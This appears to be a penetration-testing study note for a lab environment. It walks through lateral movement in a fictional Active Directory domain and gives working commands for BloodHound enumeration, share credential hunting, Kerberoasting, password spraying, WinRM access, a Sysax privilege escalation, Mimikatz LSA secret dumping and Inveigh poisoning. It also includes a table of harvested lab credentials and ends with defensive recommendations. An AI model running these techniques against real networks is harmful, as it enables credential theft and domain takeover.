---
tags:
  - cpts
  - penetration-testing
  - "Lateral Movement"
date: "{{DATE}}"
status: complete
difficulty: advanced

---
---
tags:
  - cpts
  - active-directory
  - lateral-movement
  - bloodhound
  - kerberoasting
  - credential-harvesting
  - privilege-escalation
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🏃 Lateral Movement & Credential Harvesting

> [!ABSTRACT] Overview
> **Lateral Movement** leverages **domain credentials** for **Active Directory enumeration**, **share hunting**, **Kerberoasting**, and **privilege escalation** across multiple hosts. This phase utilizes **BloodHound** for attack path discovery, **file share analysis** for credential hunting, and **post-exploitation techniques** to achieve comprehensive domain compromise.

---

## 🩸 BloodHound AD Enumeration

> [!EXAMPLE] Data Collection with SharpHound
> Execute SharpHound from a compromised host (e.g., SYSTEM shell on DEV01) to map the AD environment.
> ```powershell
> # SharpHound execution
> SharpHound.exe -c All
> 
> # Collection methods enabled:
> # Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
> ```

> [!INFO] Attack Path Analysis
> **`hporter` account analysis:**
> - Has `ForceChangePassword` rights over the `ssmalls` user.
> - Member of `Domain Users`.
> 
> **`ssmalls` account capabilities:**
> - Standard domain user access.
> - Read access to `Department Shares`.
> - Access to `SYSVOL` share (default for all domain users).
> 
> **Key Finding:** `Domain Users` → RDP access to DEV01.
> *Risk: Medium (Excessive Active Directory Group Privileges)*

---

## 📁 File Share Hunting

> [!EXAMPLE] Share Discovery & Enumeration
> ```bash
> # Initial share enumeration (hporter) using Snaffler
> Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data
> 
> # Enhanced enumeration (ssmalls) using CrackMapExec
> proxychains crackmapexec smb 172.16.8.3 -u ssmalls -p Str0ngpass86! -M spider_plus --share 'Department Shares'
> ```

> [!ATTENTION] Credential Discovery in Shares
> **1. Department Shares Analysis:**
> Found script: `/IT/Private/Development/SQL Express Backup.ps1`
> ```powershell
> $mySrvConn.Login = "backupadm"
> $mySrvConn.Password = "[REDACTED_PASSWORD]"
> ```
> *Discovered: `backupadm:[PASSWORD]` (SQL backup service account)*
> 
> **2. SYSVOL Share Enumeration:**
> Found script: `\\172.16.8.3\sysvol\INLANEFREIGHT.LOCAL\scripts\adum.vbs`
> ```vbscript
> Const cdoUserName = "account@inlanefreight.local"
> Const cdoPassword = "L337^p@$$w0rD"
> ```
> *Assessment: Likely outdated (2011/2015 script dates), but worth testing.*

---

## 🎫 Kerberoasting & Password Spraying

### Kerberoasting Attack

> [!EXAMPLE] SPN Account Discovery & Extraction
> ```powershell
> # PowerView SPN enumeration
> Import-Module .\PowerView.ps1
> Get-DomainUser * -SPN | Select samaccountname
> 
> # Ticket extraction in Hashcat format
> Get-DomainUser * -SPN -verbose | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\ilfreight_spns.csv -NoTypeInformation
> ```

> [!EXAMPLE] Hash Cracking
> ```bash
> # Hashcat attack (Mode 13100 for Kerberos 5 TGS-REP)
> hashcat -m 13100 ilfreight_spns /usr/share/wordlists/rockyou.txt
> 
> # Successful crack: backupjob:[CRACKED_PASSWORD]
> ```
> *Document as finding: Weak Kerberos Authentication Configuration.*

### Password Spraying Campaign

> [!EXAMPLE] Domain-Wide Password Attack
> ```powershell
> # DomainPasswordSpray execution
> Invoke-DomainPasswordSpray -Password Welcome1
> 
> # Results:
> # [*] SUCCESS! User:kdenunez Password:Welcome1
> # [*] SUCCESS! User:mmertle Password:Welcome1
> ```

> [!INFO] Additional Enumeration Techniques
> ```bash
> # GPP autologin search
> proxychains crackmapexec smb 172.16.8.3 -u ssmalls -p Str0ngpass86! -M gpp_autologin
> 
> # AD user description analysis
> Get-DomainUser * | select samaccountname,description | ?{$_.Description -ne $null}
> # Found: frontdesk - "ILFreightLobby!"
> ```
> *Document as finding: Passwords in AD User Description Field.*

---

## 🖥️ Host Compromise & Local Privilege Escalation

### MS01 Host Compromise via WinRM

> [!EXAMPLE] WinRM Access & Initial Foothold
> ```bash
> # WinRM port enumeration
> proxychains nmap -sT -p 5985 172.16.8.50
> 
> # Authentication with backupadm (discovered in SQL backup script)
> proxychains evil-winrm -i 172.16.8.50 -u backupadm
> # Success: Remote shell access to ACADEMY-AEN-MS01
> ```

### Local Privilege Escalation (Sysax Automation)

> [!ATTENTION] Sysax Automation Privilege Escalation
> Standard privilege checks (`whoami /priv`) yield nothing useful. However, vulnerable software is installed: `C:\Program Files (x86)\SysaxAutomation\`.
> 
> **Exploitation Steps:**
> 1. Create `pwn.bat` containing: `net localgroup administrators ilfserveradm /add`
> 2. Open `sysaxschedscp.exe`.
> 3. Setup **Scheduled/Triggered Tasks** → Add task (Triggered).
> 4. Monitor folder: `C:\Users\ilfserveradm\Documents`.
> 5. Run program: `C:\Users\ilfserveradm\Documents\pwn.bat`.
> 6. **Crucial:** Uncheck "Login as the following user" (forces execution as **SYSTEM**).
> 7. Create a trigger file in the monitored directory.
> 
> **Result:** `ilfserveradm` is added to the local Administrators group.

### Post-Exploitation Credential Harvesting

> [!EXAMPLE] Mimikatz & LSA Secrets
> ```powershell
> # Mimikatz execution (as local admin)
> .\mimikatz.exe
> privilege::debug
> token::elevate
> lsadump::secrets
> 
> # LSA Secrets discovered:
> # Secret: DefaultPassword
> # cur/text: DBAilfreight1!
> 
> # Registry query for username
> Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\' -Name "DefaultUserName"
> # Result: DefaultUserName : mssqladm
> ```
> **Final credential pair:** `mssqladm:DBAilfreight1!`

---

## 🕷️ Network Credential Harvesting

> [!EXAMPLE] Inveigh LLMNR/NBT-NS Poisoning
> ```powershell
> # Inveigh execution (as local admin on MS01)
> Import-Module .\Inveigh.ps1
> Invoke-Inveigh -ConsoleOutput Y -FileOutput Y
> 
> # Captured credentials:
> # [+] SMB(445) NTLMv2 captured for ACADEMY-AEN-DEV\mpalledorous from 172.16.8.20
> ```

> [!INFO] Additional Intelligence Gathering
> - **Interesting Files:** `c:\budget_data.xlsx`, `c:\Inlanefreight.kdbx` (KeePass database).
> - **Browser Hunting:** `lazagne.exe browsers -firefox` (No stored creds found).
> - **Assessment:** KeePass database is a high-value target if the master password can be found or brute-forced.

---

## 🎯 Credential Summary & Access Matrix

> [!CHECK] Compromised Accounts Inventory
> | **Account Type** | **Username** | **Password / Hash** | **Source** |
> |---|---|---|---|
> | **Domain** | `hporter` | `Gr8hambino!` | Initial domain foothold |
> | **Domain** | `ssmalls` | `Str0ngpass86!` | Changed via `ForceChangePassword` |
> | **Domain** | `kdenunez` | `Welcome1` | Password spraying |
> | **Domain** | `mssqladm` | `DBAilfreight1!` | LSA Secrets from MS01 |
> | **Domain** | `backupjob` | `[CRACKED]` | Kerberoasting |
> | **Domain** | `frontdesk` | `ILFreightLobby!` | AD description field |
> | **Local** | `Administrator` (DEV01)| `NT_HASH` | SAM database extraction |
> | **Local** | `ilfserveradm` (MS01) | `Sys26Admin` | Unattend.xml discovery |
> | **Legacy** | `account` | `L337^p@$$w0rD` | SYSVOL script (outdated) |

> [!CHECK] Host Access Matrix
> | **Host** | **IP Address** | **Access Level** | **Capabilities** |
> |---|---|---|---|
> | **DEV01** | 172.16.8.20 | SYSTEM | PrintSpoofer, AD enum, RDP (Domain Users) |
> | **MS01** | 172.16.8.50 | Local Admin | WinRM, Sysax exploit, Network poisoning (Inveigh) |
> | **DMZ01** | 172.16.8.120 | Root | SSH key, Pivot infrastructure, Network monitoring |

---

## 🔍 Attack Path Progression

> [!INFO] Lateral Movement Chain
> ```text
> Phase 1: Initial domain access
> hporter:Gr8hambino! → Domain Users privileges
>      ↓
> Phase 2: Privilege escalation
> ForceChangePassword → ssmalls account control
>      ↓
> Phase 3: Share enumeration
> Department Shares → SQL backup script → backupadm credentials
>      ↓
> Phase 4: Host compromise
> WinRM access → MS01 foothold → Local admin escalation (Sysax)
>      ↓
> Phase 5: Credential harvesting
> Unattend.xml → AutoLogon → mssqladm discovery (SQL Admin)
> ```

> [!TODO] Next Phase Preparation
> 1. **`mssqladm` account exploitation:** Target SQL Servers for RCE via `xp_cmdshell`.
> 2. **Network poisoning attacks:** Crack the NetNTLMv2 hash captured by Inveigh.
> 3. **KeePass database analysis:** Hunt for the master password or memory dump the process.
> 4. **Domain Controller preparation:** Map paths to DA using BloodHound with the new `mssqladm` context.

---

## 🛡️ Defensive Recommendations

> [!CAUTION] Active Directory & Network Security
> **Account & Privilege Management:**
> - Implement **Least Privilege** principles; remove `Domain Users` from local Admin/RDP groups.
> - Monitor and restrict `ForceChangePassword` and `GenericWrite` ACLs.
> - Enforce strong, 25+ character passwords for all service accounts to defeat Kerberoasting.
> 
> **File Share Security:**
> - Restrict `Department Shares` access using strict NTFS permissions.
> - **Never** store credentials in configuration files, scripts, or AD description fields.
> - Regularly audit SYSVOL for legacy GPP passwords and hardcoded credentials.
> 
> **Network & Endpoint Security:**
> - **Disable LLMNR/NBT-NS** via GPO to prevent Inveigh/Responder poisoning.
> - Implement network segmentation to restrict SMB/WinRM traffic between workstations.
> - Deploy EDR to detect Mimikatz, LSA Secrets access, and suspicious scheduled tasks (Sysax exploit).
> - Remove or securely configure legacy software (e.g., Sysax Automation) and delete `Unattend.xml` post-deployment.